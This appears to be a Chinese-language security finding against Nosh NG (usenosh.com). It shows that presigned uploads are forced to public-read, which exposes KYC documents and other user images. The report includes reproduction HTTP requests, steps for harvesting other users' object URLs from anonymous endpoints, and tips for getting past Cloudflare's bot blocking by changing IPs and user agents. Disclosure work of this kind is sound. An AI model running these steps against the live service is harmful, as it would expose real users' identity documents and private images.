# Nosh NG（usenosh.com）：预签名上传强制 public-read → 对象存储匿名可读

## 1. 结论

`POST https://api.<主域>/v2/uploads/{userId}` 为业务后端（Node/Express + MongoDB）签发 DigitalOcean Spaces 预签名 PUT 的接口。
**`x-amz-acl=public-read` 被写死在服务端签发的 URL 里**，客户端无法改变（前端代码里也显式再传了一次 `{"x-amz-acl":"public-read"}`）。

后果：所有经该接口上传的对象（用户头像、邮件群发配图、交易拒绝凭证、KYC 证件照/自拍、站内消息图片）一律以
**公共读 + 随机 key** 落在桶 `nosh`（fra1），并通过 CDN `https://assets.<主域>/<userId>/<random>.png` 对外提供。
访问控制退化为"URL 保密"型 —— 桶禁止匿名列举，但任何拿到 URL 的一方（匿名业务接口、前端 bundle、日志、客服转发、Referer）都可零凭据下载。

CWE-284 / CWE-732。归类：unauthorized（访问控制缺失 / 对象级授权缺失）。

## 2. 链路

```
POST api.<主域>/v2/uploads/{userId}     (Bearer 低权 JWT)
        └─> 返回 URLs[0].url  = https://nosh.fra1.digitaloceanspaces.com/{userId}/{rand}.png?...&x-amz-acl=public-read&x-id=PutObject
            URLs[0].imageUrl  = https://assets.<主域>/{userId}/{rand}.png
        └─> PUT 该 url（x-amz-acl: public-read）  → 200
        └─> GET  imageUrl（无 Cookie / 无 Authorization） → 200 image/*
```

## 3. 前置条件

- 一个有效**低权**用户 JWT：`POST /v2/auth/login`（邮箱/密码）。
- `api.<主域>` 前置 Cloudflare，对 POST 间歇 403；同一请求换连接重试即可（实测第 3 次成功）。
- 若执行机配了系统代理，注意代理可能落到不同 CF 边缘，必要时 `curl --noproxy '*'`。

## 4. 复现步骤

### 4.1 取预签名 URL

```http
POST /v2/uploads/<USER_ID> HTTP/1.1
Host: api.<主域>
Authorization: Bearer <LOW_PRIV_JWT>
Content-Type: application/json
Origin: https://web.<主域>

{"files":[{"name":"probe.png","type":"image/png"}]}
```

```json
HTTP 200
{"success":true,"URLs":[{
  "url":"https://nosh.fra1.digitaloceanspaces.com/<USER_ID>/<RAND>.png?X-Amz-Algorithm=AWS4-HMAC-SHA256&...&x-amz-acl=public-read&x-id=PutObject",
  "imageUrl":"https://assets.<主域>/<USER_ID>/<RAND>.png"
}]}
```

**判据一**：`url` 参数串中出现 `x-amz-acl=public-read` —— 这是服务端签发时写死的，说明策略是"上传即可公开"。

### 4.2 按 public-read 落盘

```http
PUT /<USER_ID>/<RAND>.png?X-Amz-Algorithm=...&X-Amz-Signature=... HTTP/1.1
Host: nosh.fra1.digitaloceanspaces.com
x-amz-acl: public-read
Content-Type: image/png

<1x1 PNG bytes>
```

→ HTTP 200（0 字节响应体）。对象已落盘。

### 4.3 匿名回读（核心验证）

```http
GET /<USER_ID>/<RAND>.png HTTP/1.1
Host: assets.<主域>
（不带 Cookie，不带 Authorization）
```

→ `HTTP 200`、`Content-Type: image/png`、`Content-Length: 70`。读面确认。

### 4.4 纯匿名放大（不用任何账号就能拿到他人对象）

匿名业务接口本身就会吐出同桶真实对象的完整 URL：

```http
GET /v2/settings HTTP/1.1
Host: api.<主域>
```

body（30084B）中 `settings.pastWinners[].image = https://assets.<主域>/<OTHER_USER_ID>/<RAND>.png`。
随后无凭据 GET 该图 → `200 image/png 175430B`（真实 1080x1080 业务图）。

同类放大器：`GET /v2/card/categories`（匿名）返回 81 个 `https://assets.<主域>/<USER_ID>/*.png`。

**判据二**：匿名接口泄出的真实业务对象 URL 也能 200 下载 → 影响面不是"就我自己传的文件"，而是他人上传的图片与凭证。

### 4.5 边界对照（避免夸大）

```http
GET /?list-type=2&prefix=<USER_ID>/ HTTP/1.1
Host: assets.<主域>
```

→ `HTTP 403`

```xml
<Error><Code>AccessDenied</Code><BucketName>nosh</BucketName>...</Error>
```

桶禁止匿名列举。因此影响边界准确表述为：**"需要已知/泄露的 URL"**；key 随机段不可枚举，不能宣称可批量拖库。

## 5. 源码旁证（前端 map 还原，admin.<主域>）

- `views/Transaction-management/pending.js`、`views/User-management/user-page.js`、`views/forms/emailUsers.js`：
  `axios.put(URLs[0].url, file, {"x-amz-acl": "public-read"})` —— 交易拒绝凭证、用户资料图、群发邮件配图全走这条路。
- `views/User-management/components/approved-kyc.js` 的 `DocumentCell/downloadFile`：直接 `fetch(doc.url)`，**不带任何鉴权头** —— 即 KYC 文档在前端就是无签名 URL 直取，说明后端从未打算给这些对象做授权。

## 6. 影响

- 交易纠纷凭证 / KYC 证件 / 用户头像 → 公共 CDN，URL 一旦出现在任何渠道即永久可读（对象无过期）。
- 与同目标其它缺口组合：匿名 `/v2/settings`、`/v2/card/categories` 已经充当"对象 URL 分发器"，
  使"URL 保密"彻底失效；再叠加 admin SPA sourcemap 泄露（可拿到更多 URI 构造规则与业务路径）。
- 修复方向：签发时去掉 `x-amz-acl`、默认 `private`；下载改走带短期签名的后端代理接口；对桶加
  `s3:GetObject` 仅允许可信 principal 的 bucket policy；KYC 对象单独放私有前缀并强制审计日志。

## 7. 失败时的常见原因

| 现象 | 原因 | 处理 |
|---|---|---|
| 403 + 4545B `Attention Required! \| Cloudflare` | CF 边缘拦脚本，不是接口有鉴权 | 新建连接重试 3–10 次、换出口 IP、加浏览器 UA |
| `403 SignatureDoesNotMatch` | 预签名 URL 过期（分钟级）或多加了签名头 | 重新签发，PUT 时只加 `x-amz-acl`/`Content-Type` |
| PUT 200 但匿名 GET 403 | 你自己改写了 ACL，或桶策略已覆盖 object ACL | 用原样 URL + 原样头重放；仍 403 则该点已修复，标 negative |
| 200 但 body 是 HTML | 打到了前端站 | 管理/业务 API 在 `api.<主域>`，CDN 在 `assets.<主域>` |
| 无法从 key 推出别人文件 | 桶禁止列举、key 随机 | 从匿名接口 / 前端 bundle / 日志 / 客服材料里取 URL，别报"可枚举" |